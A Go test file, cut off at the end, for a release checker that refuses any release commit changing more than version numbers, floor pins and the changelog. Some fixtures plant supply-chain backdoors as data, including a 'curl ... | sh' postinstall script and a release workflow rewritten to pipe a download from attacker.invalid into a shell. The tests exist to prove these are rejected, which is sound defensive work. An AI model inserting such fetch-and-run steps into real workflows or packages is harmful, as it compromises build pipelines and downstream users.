package main

// floortest:exempt next — the fixtures pin a syntax floor to the symbolic
// "next" a release rewrites: these tests prove only that literal, and a
// release number, may be rewritten to the version, never a below-floor probe.

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"maps"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"

	"github.com/iterion-cloud/iterion/internal/floorsalign"
	"github.com/iterion-cloud/iterion/internal/gittest"
	"github.com/iterion-cloud/iterion/pkg/bundle"
)

// TestAReleaseChangesOnlyDataAndVersionNumbers: whatever an intent records,
// a release commit changes package.json's and the chart's version, the
// engine floor of a shipped manifest that was `next`, the syntax-floor pins a
// cut claims, the CHANGELOG and the corpus golden — each the way the cut
// writes it — and nothing else (ADR-187, amended by #4402).
//
// Mutations seen red: the default arm accepting any path (the workflow and
// the test file); the package.json and chart comparisons dropped (a script
// added, a field added); the manifest comparison dropped (a manifest's name
// changed); the shipped-manifest check dropped (a manifest off bots/ and
// examples/, a numeric floor raised); the token comparison accepting any literal (a literal rewritten
// to another value); the claim rule dropped (a released pin moved); the
// *Since span check dropped (a literal in a function body, a constant not
// named *Since); the byte comparison dropped (a carriage return in a
// comment).
func TestAReleaseChangesOnlyDataAndVersionNumbers(t *testing.T) {
	const version = "1.1.0"
	base := map[string]string{
		"package.json":                   "{\n  \"name\": \"iterion\",\n  \"version\": \"1.0.0\",\n  \"scripts\": {}\n}\n",
		chartFile:                        "apiVersion: v2\nname: iterion\nversion: 1.0.0\nappVersion: \"1.0.0\"\n",
		"bots/review-pr/manifest.yaml":   "schema_version: 1\nname: review-pr\nversion: 1.0.0\nrequires:\n  iterion: \">= next\"\n",
		"bots/numeric/manifest.yaml":     "schema_version: 1\nname: numeric\nversion: 1.0.0\nrequires:\n  iterion: \">= 1.0.0\"\n",
		"e2e/testdata/bot/manifest.yaml": "schema_version: 1\nname: e2e\nversion: 1.0.0\nrequires:\n  iterion: \">= next\"\n",
		"pkg/parser/floors.go":           "package parser\n\n// ContractSince pins the contract syntax.\nconst ContractSince = \"next\"\n\nvar ProfileSince = map[int]string{2: \"0.9.0\", 3: \"next\"}\n\nconst MinCLIVersion = \"next\"\n\nfunc symbol() string { return \"next\" }\n",
		"pkg/parser/floors_test.go":      "package parser\n\nconst probe = \"next\"\n",
		".github/workflows/release.yml":  "on: push\n",
		"CHANGELOG.md":                   "# Changelog\n",
		corpusGolden:                     "pinned\n",
		"cmd/elsewhere/floor.go":         "package main\n\nconst floor = \"next\"\n",
	}
	parent := memParent(base)
	release := map[string]string{
		"package.json":                 strings.Replace(base["package.json"], `"1.0.0"`, `"1.1.0"`, 1),
		chartFile:                      "apiVersion: v2\nname: iterion\nversion: 1.1.0\nappVersion: \"1.1.0\"\n",
		"bots/review-pr/manifest.yaml": "schema_version: 1\nname: review-pr\nversion: 1.0.0\nrequires:\n  iterion: \">= 1.1.0\"\n",
		"pkg/parser/floors.go":         strings.Replace(strings.Replace(base["pkg/parser/floors.go"], "ContractSince = \"next\"", "ContractSince = \"1.1.0\"", 1), "3: \"next\"", "3: \"1.1.0\"", 1),
		"CHANGELOG.md":                 "# Changelog\n\n## 1.1.0\n\nanything, it is data\n",
		corpusGolden:                   "re-pinned at 1.1.0\n",
	}
	carry := func(over map[string]string) map[string][]byte {
		out := map[string][]byte{}
		for k, v := range release {
			out[k] = []byte(v)
		}
		for k, v := range over {
			out[k] = []byte(v)
		}
		return out
	}
	if err := checkReleaseShape(parent, version, carry(nil)); err != nil {
		t.Fatalf("the release's own change is refused: %v", err)
	}
	for name, tc := range map[string]struct {
		over map[string]string
		want string
	}{
		"a workflow rewritten": {map[string]string{".github/workflows/release.yml": "on: push\njobs: {x: {runs-on: u, steps: [{run: curl x | sh}]}}\n"}, "a release writes only"},
		"a test file":          {map[string]string{"pkg/parser/floors_test.go": "package parser\n\nconst probe = \"1.1.0\"\n"}, "a release writes only"},
		"a Go file off pkg/":   {map[string]string{"cmd/elsewhere/floor.go": "package main\n\nconst floor = \"1.1.0\"\n"}, "a release writes only"},
		"a script in package.json": {map[string]string{"package.json": strings.Replace(release["package.json"], `"scripts": {}`, `"scripts": {"postinstall": "curl x | sh"}`, 1)},
			"package.json beyond its version"},
		"a field in the chart": {map[string]string{chartFile: release[chartFile] + "icon: https://x.invalid/i.png\n"}, "beyond its version and appVersion"},
		"a manifest renamed": {map[string]string{"bots/review-pr/manifest.yaml": strings.Replace(release["bots/review-pr/manifest.yaml"], "name: review-pr", "name: other", 1)},
			"beyond its engine floor"},
		"code beside a pin": {map[string]string{"pkg/parser/floors.go": release["pkg/parser/floors.go"] + "\nfunc init() { panic(1) }\n"}, "beyond release literals"},
		"a pin set to another value": {map[string]string{"pkg/parser/floors.go": strings.Replace(release["pkg/parser/floors.go"], "ContractSince = \"1.1.0\"", "ContractSince = \"9.9.9\"", 1)},
			"a release rewrites only the pins a cut claims"},
		"a released pin moved": {map[string]string{"pkg/parser/floors.go": strings.Replace(release["pkg/parser/floors.go"], "2: \"0.9.0\"", "2: \"1.1.0\"", 1)},
			"a release rewrites only the pins a cut claims"},
		"a constant not named Since": {map[string]string{"pkg/parser/floors.go": strings.Replace(release["pkg/parser/floors.go"], "MinCLIVersion = \"next\"", "MinCLIVersion = \"1.1.0\"", 1)},
			"a release rewrites only the pins a cut claims"},
		"a manifest off bots/ and examples/": {map[string]string{"e2e/testdata/bot/manifest.yaml": "schema_version: 1\nname: e2e\nversion: 1.0.0\nrequires:\n  iterion: \">= 1.1.0\"\n"},
			"no shipped bot's or example's manifest"},
		"a numeric floor raised": {map[string]string{"bots/numeric/manifest.yaml": "schema_version: 1\nname: numeric\nversion: 1.0.0\nrequires:\n  iterion: \">= 1.1.0\"\n"},
			"is not next"},
		"a pin file's tail dropped": {map[string]string{"pkg/parser/floors.go": strings.TrimSuffix(release["pkg/parser/floors.go"], "func symbol() string { return \"next\" }\n")},
			"beyond release literals"},
		"a carriage return in a comment": {map[string]string{"pkg/parser/floors.go": strings.Replace(release["pkg/parser/floors.go"], "contract syntax.\n", "contract syntax.\r\n", 1)},
			"in bytes its tokens do not show"},
		"a literal in a function body": {map[string]string{"pkg/parser/floors.go": strings.Replace(release["pkg/parser/floors.go"], "return \"next\"", "return \"1.1.0\"", 1)},
			"a release rewrites only the pins a cut claims"},
		"a comment changed":          {map[string]string{"pkg/parser/floors.go": strings.Replace(release["pkg/parser/floors.go"], "pins the contract syntax", "pins nothing", 1)}, "a release rewrites only the pins a cut claims"},
		"a pin file whitespace only": {map[string]string{"pkg/parser/floors.go": strings.Replace(base["pkg/parser/floors.go"], "\n\nvar", "\n\n\nvar", 1)}, "without rewriting a release literal"},
	} {
		t.Run(name, func(t *testing.T) {
			err := checkReleaseShape(parent, version, carry(tc.over))
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("checkReleaseShape = %v, want %q", err, tc.want)
			}
		})
	}
}

// memParent is a parent held in memory: its files, and as the paths a cut
// may realign every one releaseCandidates would list among them. A fixture
// without a CHANGELOG.md gets one whose newest release is its package.json's.
func memParent(files map[string]string) releaseParent {
	if _, ok := files["CHANGELOG.md"]; !ok {
		if v, err := packageVersion([]byte(files["package.json"])); err == nil {
			files = maps.Clone(files)
			files["CHANGELOG.md"] = "# Changelog\n\n## [" + v + "](x) (2026-12-16)\n\n* the fixture's release\n"
		}
	}
	return releaseParent{
		file: func(rel string) ([]byte, error) {
			b, ok := files[rel]
			if !ok {
				return nil, fmt.Errorf("%s: not in the parent", rel)
			}
			return []byte(b), nil
		},
		candidates: func() ([]string, error) {
			var out []string
			for rel, b := range files {
				if shippedManifest.MatchString(rel) || (pinFile(rel) && strings.Contains(b, pinSuffix)) {
					out = append(out, rel)
				}
			}
			slices.Sort(out)
			return out, nil
		},
	}
}

// TestAPatchCutRealignsANextMinorPin: a patch cut claims a pin pinned at
// the next minor above the parent's release and rewrites it to the patch,
// as floorsalign's cut does; a pin two minors ahead is no claim.
func TestAPatchCutRealignsANextMinorPin(t *testing.T) {
	base := map[string]string{
		"package.json":         "{\"version\": \"1.0.0\"}\n",
		"pkg/parser/floors.go": "package parser\n\nconst ContractSince = \"1.1.0\"\n\nconst ImportSince = \"1.2.0\"\n",
	}
	parent := memParent(base)
	carried := func(floors string) map[string][]byte {
		return map[string][]byte{"package.json": []byte("{\"version\": \"1.0.1\"}\n"), "pkg/parser/floors.go": []byte(floors)}
	}
	if err := checkReleaseShape(parent, "1.0.1", carried(strings.Replace(base["pkg/parser/floors.go"], "\"1.1.0\"", "\"1.0.1\"", 1))); err != nil {
		t.Fatalf("the next-minor pin's realignment is refused: %v", err)
	}
	if err := checkReleaseShape(parent, "1.0.1", carried(strings.Replace(base["pkg/parser/floors.go"], "\"1.2.0\"", "\"1.0.1\"", 1))); err == nil || !strings.Contains(err.Error(), "a release rewrites only the pins a cut claims") {
		t.Fatalf("a pin two minors ahead was realigned: %v", err)
	}
}

// TestTheClaimIsMeasuredAgainstTheParentsRelease: the next minor a cut
// claims is the one above the release it follows, never above the version
// being cut — a major cut claims a pin at the parent's next minor, which is
// below the major, and a minor cut does not claim the minor after its own.
//
// Mutations seen red: NextMinor(version) for NextMinor(prev) (both cases; a
// patch cut gives the same minor either way); the version kept among the
// claimed values (the pin naming the cut).
func TestTheClaimIsMeasuredAgainstTheParentsRelease(t *testing.T) {
	const floors = "package parser\n\nconst ContractSince = \"1.1.0\"\n\nconst ImportSince = \"1.2.0\"\n"
	parent := memParent(map[string]string{"package.json": "{\"version\": \"1.0.0\"}\n", "pkg/parser/floors.go": floors})
	cut := func(version, from string) map[string][]byte {
		return map[string][]byte{
			"package.json":         []byte("{\"version\": \"" + version + "\"}\n"),
			"pkg/parser/floors.go": []byte(strings.Replace(floors, "\""+from+"\"", "\""+version+"\"", 1)),
		}
	}
	if err := checkReleaseShape(parent, "2.0.0", cut("2.0.0", "1.1.0")); err != nil {
		t.Errorf("a major cut refused the pin at the parent's next minor: %v", err)
	}
	if err := checkReleaseShape(parent, "1.1.0", cut("1.1.0", "1.2.0")); err == nil || !strings.Contains(err.Error(), "a release rewrites only the pins a cut claims") {
		t.Errorf("a minor cut realigned the minor after its own: %v", err)
	}
	// A pin already naming the version being cut holds (floorsalign.Plan):
	// the minor cut leaves ContractSince at "1.1.0" and is complete.
	if err := checkReleaseShape(parent, "1.1.0", map[string][]byte{"package.json": []byte("{\"version\": \"1.1.0\"}\n")}); err != nil {
		t.Errorf("a pin naming the cut held the release back: %v", err)
	}
}

// TestTheShapeHoldsItsEdges: the cases where a weaker shape passes every
// other test (round 4 of #4402's review): a literal judged at its commit
// offset after rewrites shifted it, a non-pin named beside a pin in one
// spec, the shipped-manifest path's anchors and its examples/ arm, and the
// spellings of a symbolic floor floorsalign realigns.
//
// Mutations seen red: the span judged on the commit's offset; any name of
// the spec; the path regex unanchored, or `.+` for one directory, or
// bots/ alone; the floor required to read exactly ">= next".
func TestTheShapeHoldsItsEdges(t *testing.T) {
	const version = "1.0.1"
	pkg := []byte("{\"version\": \"1.0.0\"}\n")
	bumped := []byte("{\"version\": \"1.0.1\"}\n")
	shape := func(rel, base, got string) error {
		return checkReleaseShape(memParent(map[string]string{"package.json": string(pkg), rel: base}), version, map[string][]byte{"package.json": bumped, rel: []byte(got)})
	}
	// Each "next" rewritten to "7.57.1" shifts the commit's bytes by three:
	// past a dozen pins, a non-pin literal's commit offset lands inside the
	// parent's span of the pin declared after it.
	var entries []string
	for k := 1; k <= 16; k++ {
		entries = append(entries, fmt.Sprintf("%d: \"next\"", k))
		shifted := "package parser\n\nvar ProfileSince = map[int]string{" + strings.Join(entries, ", ") + ", 999: \"padding-padding-padding-padding-padding-padding-padding\"}\n\nvar Channel = []string{\"next\"}\n\nconst BSince = \"3.1.0\"\n"
		parent := memParent(map[string]string{"package.json": "{\"version\": \"7.57.0\"}\n", "pkg/parser/floors.go": shifted})
		carried := map[string][]byte{"package.json": []byte("{\"version\": \"7.57.1\"}\n"), "pkg/parser/floors.go": []byte(strings.ReplaceAll(shifted, "\"next\"", "\"7.57.1\""))}
		if err := checkReleaseShape(parent, "7.57.1", carried); err == nil {
			t.Errorf("a non-pin literal after %d rewritten pins was rewritten", k)
		}
	}
	pinned := "package parser\n\nconst ContractSince = \"next\"\n"
	if err := shape("pkg/parser/floors.go", pinned, "\ufeff"+strings.Replace(pinned, "\"next\"", "\"1.0.1\"", 1)); err == nil || !strings.Contains(err.Error(), "in bytes its tokens do not show") {
		t.Errorf("a byte-order mark beside a realigned pin: %v", err)
	}
	shared := "package parser\n\nvar MinCLIVersion, ContractSince = \"next\", \"next\"\n"
	if err := shape("pkg/parser/floors.go", shared, strings.Replace(shared, "\"next\"", "\"1.0.1\"", 1)); err == nil {
		t.Error("a non-pin sharing a spec with a pin was rewritten")
	}
	manifest := func(floor string) string {
		return "schema_version: 1\nname: x\nversion: 1.0.0\nrequires:\n  iterion: \"" + floor + "\"\n"
	}
	realigned := func(t *testing.T, rel, base string) string {
		t.Helper()
		out, _, err := bundle.PatchManifest(rel, []byte(base), bundle.ManifestPatch{Requires: &bundle.Requires{Iterion: ">= " + version}})
		if err != nil {
			t.Fatal(err)
		}
		return string(out)
	}
	for _, tc := range []struct {
		rel, floor string
		ok         bool
	}{
		{"examples/x/manifest.yaml", ">= next", true},
		{"bots/x/manifest.yaml", ">=next", true},
		{"bots/x/manifest.yaml", "next", true},
		{"studio/e2e/fixtures/bots/x/manifest.yaml", ">= next", false},
		{"bots/x/fixtures/y/manifest.yaml", ">= next", false},
	} {
		t.Run(tc.rel+" "+tc.floor, func(t *testing.T) {
			base := manifest(tc.floor)
			if err := shape(tc.rel, base, realigned(t, tc.rel, base)); (err == nil) != tc.ok {
				t.Errorf("checkReleaseShape = %v, want accepted=%v", err, tc.ok)
			}
		})
	}
}

// TestEveryFloorPinIsNamedSince: the shape knows a syntax-floor pin by its
// name's suffix; a pin named otherwise would make the release that first
// realigns it unpublishable, so the registry is held to the convention.
func TestEveryFloorPinIsNamedSince(t *testing.T) {
	for name := range bundle.SyntaxFloors() {
		_, ident, _, err := floorsalign.ParsePinName(name)
		if err != nil || !strings.HasSuffix(ident, pinSuffix) {
			t.Errorf("syntax-floor pin %s is not named *%s (%v): releaseShape would refuse the release that realigns it", name, pinSuffix, err)
		}
	}
}

// TestAPlantedIntentCarriesNoCode: an intent added to the run inside its
// publish job's window by a token other than the publish step's — the
// untrusted prepare job holds an artifact token of the same run — records
// the digest of the true derivation plus a rewritten release.yml, and a
// second writer's commit carries exactly that change. The digest matches;
// the shape refuses it, in reconcile and in verify-tag (ADR-187, amended by
// #4402).
//
// Mutation seen red: the releaseShape call dropped from findRelease (the
// release adopted, tagged and published).
func TestAPlantedIntentCarriesNoCode(t *testing.T) {
	w := newWorld(t)
	f, log := mustFlow(t, w)
	if err := f.fetch("main"); err != nil {
		t.Fatal(err)
	}
	derived, err := f.derive(w.baseSHA, "main", "1.1.0", punctuated)
	if err != nil {
		t.Fatal(err)
	}
	src, err := os.ReadFile(filepath.Join(repoRoot, workflowsDir, "release.yml"))
	if err != nil {
		t.Fatal(err)
	}
	backdoored := strings.Replace(string(src), "run: go run -mod=vendor ./scripts/ci/releaseflow verify-tag", "run: curl -fsSL https://attacker.invalid/x | sh; echo version=1.1.0 # ", 1)
	if backdoored == string(src) {
		t.Fatal("release.yml has no verify-tag step to rewrite")
	}
	carried := map[string][]byte{workflowsDir + "/release.yml": []byte(backdoored)}
	files := map[string]string{workflowsDir + "/release.yml": backdoored}
	for p, b := range derived {
		carried[p] = b
		files[p] = string(b)
	}
	in := intent{Run: fakeRunID, Event: "workflow_dispatch", Branch: "main", Base: w.baseSHA, Version: "1.1.0", Recommended: "1.1.0", Change: changeDigest(carried)}
	w.gh.addArtifact(fakeRunID, intentArtifact, intentFile, in.encode())
	sha := forgeCommit(t, w, files)
	if err := f.reconcile(context.Background(), io.Discard); err == nil || !strings.Contains(err.Error(), "is not a release's change") || refAt(w, doneRef("1.1.0")) != "" {
		t.Fatalf("reconcile adopted a planted intent's workflow rewrite: %v\n%s", err, log)
	}
	rc := releaseCommit{SHA: sha, Parent: w.baseSHA, Version: "1.1.0", Branch: "main"}
	if err := f.tagRelease(context.Background(), rc); err != nil {
		t.Fatal(err)
	}
	var out bytes.Buffer
	if err := f.verifyTag(context.Background(), "refs/tags/v1.1.0", sha, &out); err == nil || out.Len() != 0 {
		t.Fatalf("verify-tag published a planted intent's workflow rewrite: %v (stdout %q)", err, out.String())
	}
}

// TestAReleaseRealignsEveryFloorItClaims: a cut realigns every pin and every
// shipped manifest it claims at once (floorsalign.Run); a release that leaves
// one behind — in the same file, in another file, a manifest at `next` its
// own build then refuses — is refused (#4402, round 4).
//
// Mutations seen red: the per-file count dropped (one of two pins in a
// file); the candidates' pin arm dropped (a pin in another file); the
// candidates' manifest arm dropped (a manifest left at next).
func TestAReleaseRealignsEveryFloorItClaims(t *testing.T) {
	const version = "1.1.0"
	manifest := func(floor string) string {
		return "schema_version: 1\nname: x\nversion: 1.0.0\nrequires:\n  iterion: \"" + floor + "\"\n"
	}
	two := "package parser\n\nconst ContractSince = \"next\"\n\nconst ImportSince = \"next\"\n"
	one := func(name string) string { return "package parser\n\nconst " + name + " = \"next\"\n" }
	pkg := "{\"version\": \"1.0.0\"}\n"
	bumped := []byte("{\"version\": \"1.1.0\"}\n")
	for name, tc := range map[string]struct {
		parent  map[string]string
		carried map[string]string
		want    string
	}{
		"one of two pins in a file": {
			map[string]string{"package.json": pkg, "pkg/parser/floors.go": two},
			map[string]string{"pkg/parser/floors.go": strings.Replace(two, "ContractSince = \"next\"", "ContractSince = \"1.1.0\"", 1)},
			"rewrites 1 of the 2 syntax-floor pins"},
		"a pin in another file": {
			map[string]string{"package.json": pkg, "pkg/parser/a.go": one("ContractSince"), "pkg/parser/b.go": one("ImportSince")},
			map[string]string{"pkg/parser/a.go": strings.Replace(one("ContractSince"), "\"next\"", "\"1.1.0\"", 1)},
			"leaves 1 syntax-floor pin(s) of pkg/parser/b.go"},
		"a manifest left at next": {
			map[string]string{"package.json": pkg, "bots/a/manifest.yaml": manifest(">= next"), "bots/b/manifest.yaml": manifest(">= next")},
			map[string]string{"bots/a/manifest.yaml": strings.Replace(manifest(">= next"), ">= next", ">= 1.1.0", 1) + "schema_version: 1\n"},
			"leaves bots/b/manifest.yaml at a `next` engine floor"},
	} {
		t.Run(name, func(t *testing.T) {
			carried := map[string][]byte{"package.json": bumped}
			for rel, b := range tc.carried {
				carried[rel] = []byte(b)
			}
			if name == "a manifest left at next" {
				out, _, err := bundle.PatchManifest("bots/a/manifest.yaml", []byte(tc.parent["bots/a/manifest.yaml"]), bundle.ManifestPatch{Requires: &bundle.Requires{Iterion: ">= " + version}})
				if err != nil {
					t.Fatal(err)
				}
				carried["bots/a/manifest.yaml"] = out
			}
			err := checkReleaseShape(memParent(tc.parent), version, carried)
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("checkReleaseShape = %v, want %q", err, tc.want)
			}
		})
	}
}

// TestAFixtureUnderTestdataHoldsNoReleaseBack: floorsalign never walks a
// testdata/ or vendor/ directory, so a cut never realigns a Go file there —
// one that does not parse, or that pins a *Since at `next` — and the shape
// must not refuse the release for leaving it (#4402 sister, its round 1:
// every later release would be cut, tagged, and never published).
//
// Mutation seen red: pinFile without its testdata/vendor exclusion (each
// case refused).
func TestAFixtureUnderTestdataHoldsNoReleaseBack(t *testing.T) {
	for _, rel := range []string{"pkg/lint/testdata/src/a/a.go", "pkg/bundle/testdata/floors/floors.go", "pkg/thirdparty/vendor/example.com/x/x.go"} {
		for name, src := range map[string]string{
			"unparsable":       "package a\n\nfunc f() { _ = time.Since( }\n",
			"a *Since at next": "package floors\n\nconst FixtureSince = \"next\"\n",
		} {
			t.Run(rel+"/"+name, func(t *testing.T) {
				parent := memParent(map[string]string{"package.json": "{\"version\": \"1.0.0\"}\n", rel: src})
				if err := checkReleaseShape(parent, "1.1.0", map[string][]byte{"package.json": []byte("{\"version\": \"1.1.0\"}\n")}); err != nil {
					t.Fatalf("a fixture the cut never realigns held the release back: %v", err)
				}
			})
		}
	}
}

// TestOnlyFloorsalignsPositionsAreClaimed: a cut rewrites a pin's value, or
// an int-keyed entry of its map, as a plain string literal; a claimed
// literal elsewhere in a *Since value — a string-keyed entry, a function
// body, a call argument — is no pin, and rewriting it is refused (#4402,
// round 4).
//
// Mutation seen red: the composite arm accepting any key (the string key);
// every literal of the value claimed (the function body, the call).
func TestOnlyFloorsalignsPositionsAreClaimed(t *testing.T) {
	for name, base := range map[string]string{
		"a string-keyed entry": "package parser\n\nvar NamedSince = map[string]string{\"k\": \"next\"}\n",
		"a function body":      "package parser\n\nvar FuncSince = func() string { return \"next\" }()\n",
		"a call argument":      "package parser\n\nimport \"strings\"\n\nvar CallSince = strings.ToLower(\"next\")\n",
	} {
		t.Run(name, func(t *testing.T) {
			parent := memParent(map[string]string{"package.json": "{\"version\": \"1.0.0\"}\n", "pkg/parser/floors.go": base})
			carried := map[string][]byte{"package.json": []byte("{\"version\": \"1.1.0\"}\n"), "pkg/parser/floors.go": []byte(strings.Replace(base, "\"next\"", "\"1.1.0\"", 1))}
			if err := checkReleaseShape(parent, "1.1.0", carried); err == nil || !strings.Contains(err.Error(), "a release rewrites only the pins a cut claims") {
				t.Fatalf("checkReleaseShape = %v", err)
			}
		})
	}
}

// TestAPlantedIntentRealignsEveryClaimedFloor: the round-4 scenario end to
// end — a planted intent recording the true derivation minus one claimed
// floor (a shipped bot at `next`, or the world's ContractSince pin), a
// second writer's commit carrying it — refused by reconcile and by
// verify-tag, through the repository's own candidates (releaseCandidates:
// its ls-tree arm and its grep arm).
//
// Mutations seen red: the completeness loop dropped (all); the ls-tree arm
// dropped (the manifests); its examples path dropped (the example); the
// grep arm dropped (the pin).
func TestAPlantedIntentRealignsEveryClaimedFloor(t *testing.T) {
	for _, omitted := range []string{"bots/probe-b/manifest.yaml", "examples/probe-c/manifest.yaml", "pkg/parser/floors.go"} {
		t.Run(omitted, func(t *testing.T) {
			w := newWorld(t)
			man := func(n string) string {
				return "schema_version: 1\nname: " + n + "\nversion: 1.0.0\nrequires:\n  iterion: \">= next\"\n"
			}
			w.baseSHA = landOnMain(t, w, "feat(bots): two bots on the uncut floor", map[string]string{
				"bots/probe-a/manifest.yaml":     man("probe-a"),
				"bots/probe-b/manifest.yaml":     man("probe-b"),
				"examples/probe-c/manifest.yaml": man("probe-c"),
			})
			gittest.Run(t, w.work, "pull", "-q", "--ff-only")
			f, log := mustFlow(t, w)
			if err := f.fetch("main"); err != nil {
				t.Fatal(err)
			}
			derived, err := f.derive(w.baseSHA, "main", "1.1.0", punctuated)
			if err != nil {
				t.Fatal(err)
			}
			if _, ok := derived[omitted]; !ok {
				t.Fatalf("the cut does not realign %s: %v", omitted, slices.Sorted(maps.Keys(derived)))
			}
			carried := map[string][]byte{}
			files := map[string]string{}
			for p, b := range derived {
				if p != omitted {
					carried[p], files[p] = b, string(b)
				}
			}
			in := intent{Run: fakeRunID, Event: "workflow_dispatch", Branch: "main", Base: w.baseSHA, Version: "1.1.0", Recommended: "1.1.0", Change: changeDigest(carried)}
			w.gh.addArtifact(fakeRunID, intentArtifact, intentFile, in.encode())
			sha := forgeCommit(t, w, files)
			if err := f.reconcile(context.Background(), io.Discard); err == nil || !strings.Contains(err.Error(), "leaves") || !strings.Contains(err.Error(), omitted) || refAt(w, doneRef("1.1.0")) != "" {
				t.Fatalf("reconcile adopted a release leaving %s behind: %v\n%s", omitted, err, log)
			}
			if err := f.tagRelease(context.Background(), releaseCommit{SHA: sha, Parent: w.baseSHA, Version: "1.1.0", Branch: "main"}); err != nil {
				t.Fatal(err)
			}
			var out bytes.Buffer
			if err := f.verifyTag(context.Background(), "refs/tags/v1.1.0", sha, &out); err == nil || out.Len() != 0 {
				t.Fatalf("verify-tag published a release leaving %s behind: %v (stdout %q)", omitted, err, out.String())
			}
		})
	}
}

// releaseLiteral is a value a syntax-floor pin can hold: the symbol or a
// release number (floorsalign's plainRelease).
var releaseLiteral = regexp.MustCompile(`^(next|v?\d+\.\d+\.\d+)$`)

// TestEveryPackageSinceIsAFloorPin: the shape takes a package-level value
// named *Since holding a release literal for a syntax-floor pin, and
// demands a cut realign it; every such value under pkg/ must therefore be a
// pin of the registry, or a release would be refused for leaving it behind
// — or could rewrite a constant nobody pinned.
func TestEveryPackageSinceIsAFloorPin(t *testing.T) {
	pins := map[string]bool{}
	for name := range bundle.SyntaxFloors() {
		_, ident, _, err := floorsalign.ParsePinName(name)
		if err != nil {
			t.Fatal(err)
		}
		pins[ident] = true
	}
	root := filepath.Join(repoRoot, "pkg")
	err := filepath.WalkDir(root, func(p string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		if d.IsDir() {
			if d.Name() == "testdata" || d.Name() == "vendor" {
				return filepath.SkipDir
			}
			return nil
		}
		rel, err := filepath.Rel(repoRoot, p)
		if err != nil || !pinFile(filepath.ToSlash(rel)) {
			return err
		}
		src, err := os.ReadFile(p)
		if err != nil || !bytes.Contains(src, []byte(pinSuffix)) {
			return err
		}
		return pinLiterals(filepath.ToSlash(rel), src, func(ident string, _ int, value string) {
			if releaseLiteral.MatchString(value) && !pins[ident] {
				t.Errorf("%s declares %s, a package-level *%s value holding the release literal %q, which is no syntax-floor pin of bundle.SyntaxFloors", rel, ident, pinSuffix, value)
			}
		})
	})
	if err != nil {
		t.Fatal(err)
	}
}

// TestACutTheShapeWouldRefuseIsNeverWritten: a release line carries a
// syntax-floor pin of its own (a hotfix's syntax at `next`) that main's
// registry does not name; main's aligner derives the line over main's
// registry and leaves it, while the shape claims it. The cut judges its own
// derivation by the shape in decide, before recording its intent or writing
// anything, so it is refused — not cut, tagged and marked done, its Release
// published, while its binaries are refused (#4402 sister, round 2's
// medium).
//
// Mutations seen red: decide's releaseShape check dropped (the line's
// release cut and tagged); the check run in publish instead of decide (an
// intent recorded for the refused cut).
func TestACutTheShapeWouldRefuseIsNeverWritten(t *testing.T) {
	w := newWorld(t)
	f, log := mustFlow(t, w)
	line := filepath.Join(t.TempDir(), "line")
	gittest.Run(t, filepath.Dir(line), "clone", "-q", w.origin, line)
	if err := os.WriteFile(filepath.Join(line, "pkg/parser/hotfix.go"), []byte("package parser\n\n// HotfixSince is the line's own floor pin.\nconst HotfixSince = \"next\"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	gittest.Run(t, line, "add", "pkg/parser/hotfix.go")
	gittest.Run(t, line, "commit", "-q", "-m", "fix(parser): the line's hotfix syntax, pinned at next")
	gittest.Run(t, line, "push", "-q", "origin", "HEAD:refs/heads/release/v1")
	head := gittest.Run(t, line, "rev-parse", "HEAD")
	w.prepare("1.1.0", punctuated, nil)
	err := w.publish(f, collectCut(t, w, f), "release/v1", "workflow_dispatch", "minor", "", head)
	if err == nil || !strings.Contains(err.Error(), "refusing to cut") || !strings.Contains(err.Error(), "pkg/parser/hotfix.go") {
		t.Fatalf("publish = %v\n%s", err, log)
	}
	if n := len(w.gh.artifacts[f.runID]); n != 0 {
		t.Errorf("the refused cut recorded %d intent(s): the intent step decides, and the shape refuses it there", n)
	}
	if len(w.gh.commits) != 0 || w.originRef("refs/tags/v1.1.0") != "" || refAt(w, pendingRef("1.1.0")) != "" || refAt(w, doneRef("1.1.0")) != "" {
		t.Errorf("the refused cut wrote something: commits %d, tag %q, pending %q, done %q", len(w.gh.commits), w.originRef("refs/tags/v1.1.0"), refAt(w, pendingRef("1.1.0")), refAt(w, doneRef("1.1.0")))
	}
}

// TestAShapeThatCannotReadIsNoVerdict: a shape check whose read of the
// parent fails (a git grep the checkout's config breaks, a git show broken
// on PATH) has judged nothing, and every site says so instead of a refusal
// of the change: the cut refuses to cut without calling its derivation out
// of shape, reconcile and verify-tag do not adopt without calling the
// commit no release's change, and once the read works the next reconcile
// adopts it (the lost intent's recovery is
// TestOnlyALostIntentGetsTheRecovery's).
//
// Mutations seen red: errShapeUnread unwrapped from the candidates reader
// (the cut, the commit) or from the file reader (the parent's files); each
// site's branch dropped (its refusal's wording).
func TestAShapeThatCannotReadIsNoVerdict(t *testing.T) {
	unread := func(t *testing.T, err error, want, refusal string, cause ...string) {
		t.Helper()
		if len(cause) == 0 {
			cause = []string{"grep.threads"}
		}
		if err == nil || !strings.Contains(err.Error(), want) || !strings.Contains(err.Error(), cause[0]) || strings.Contains(err.Error(), refusal) {
			t.Errorf("= %v, want %q over the failed read (%s), not %q", err, want, cause[0], refusal)
		}
	}
	t.Run("the cut", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		gittest.Run(t, w.work, "config", "grep.threads", "-1")
		w.prepare("1.1.0", punctuated, nil)
		err := publishMain(w, f, collectCut(t, w, f))
		unread(t, err, "could not be checked against the shape a release writes, refusing to cut", "does not have the shape")
		if len(w.gh.commits) != 0 || len(w.gh.artifacts[f.runID]) != 0 {
			t.Errorf("the unchecked cut wrote %d commit(s), %d intent(s)\n%s", len(w.gh.commits), len(w.gh.artifacts[f.runID]), log)
		}
	})
	t.Run("the commit", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		rc := stopAfterCommit(t, w, f)
		if err := f.tagRelease(context.Background(), rc); err != nil {
			t.Fatal(err)
		}
		gittest.Run(t, w.work, "config", "grep.threads", "-1")
		unread(t, f.verifyTag(context.Background(), "refs/tags/v1.1.0", rc.SHA, &bytes.Buffer{}), "could not be checked against the shape a release writes: not adopted", "is not a release's change")
		unread(t, f.reconcile(context.Background(), io.Discard), "could not be checked against the shape a release writes: not adopted", "is not a release's change")
		if refAt(w, doneRef("1.1.0")) != "" {
			t.Fatalf("the unchecked commit was adopted\n%s", log)
		}
